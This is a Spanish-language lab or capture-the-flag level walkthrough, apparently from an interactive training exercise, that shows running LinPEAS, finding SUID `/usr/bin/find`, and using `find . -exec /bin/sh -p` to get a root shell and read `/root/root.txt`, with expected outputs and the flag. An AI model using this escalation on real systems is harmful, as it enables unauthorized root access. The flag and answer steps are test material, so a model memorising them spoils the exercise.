# Nivel 3 — LinPEAS + escalada SUID

**Fecha:** 2026-11-26
**Objetivo:** obtener una shell de root mediante el binario SUID `/usr/bin/find` y leer `/root/root.txt`.

## Entorno

- Host: `lab.target.htb`
- Usuario inicial: `www-data`
- Binario vulnerable: `/usr/bin/find`
- Flag: `FLAG{r00t_0wn3d_via_suid_find}`

## Procedimiento

1. Abre la terminal del laboratorio y ejecuta:

```sh
./linpeas.sh --fast
```

Salida esperada (fragmento):

```text
SUID binaries:
/usr/bin/find  owner=root  mode=-rwsr-xr-x
/usr/bin/passwd  owner=root
/usr/bin/sudo  owner=root
[+] /usr/bin/find es SUID root y ejecutable por www-data
GTFOBins: find . -exec /bin/sh -p \; -quit
```

2. Lanza una shell privilegiada preservando los privilegios con `-p`:

```sh
/usr/bin/find . -exec /bin/sh -p \; -quit
```

También se acepta la forma sin ruta absoluta:

```sh
find . -exec /bin/sh -p \; -quit
```

Salida esperada:

```text
# shell lanzada a través del SUID
uid=0(root) gid=0(root) groups=0(root)
```

3. Comprueba la identidad y lee la flag:

```sh
whoami
cat /root/root.txt
```

Salida esperada:

```text
root
FLAG{r00t_0wn3d_via_suid_find}
```

## Notas

- El comando debe incluir `-exec /bin/sh -p`; ejecutar `find` sin `-exec` no escala privilegios.
- `-p` conserva los privilegios efectivos de root del binario SUID.
- En la interfaz hay fichas para `./linpeas.sh --fast`, el comando de explotación completo y los tokens sueltos.
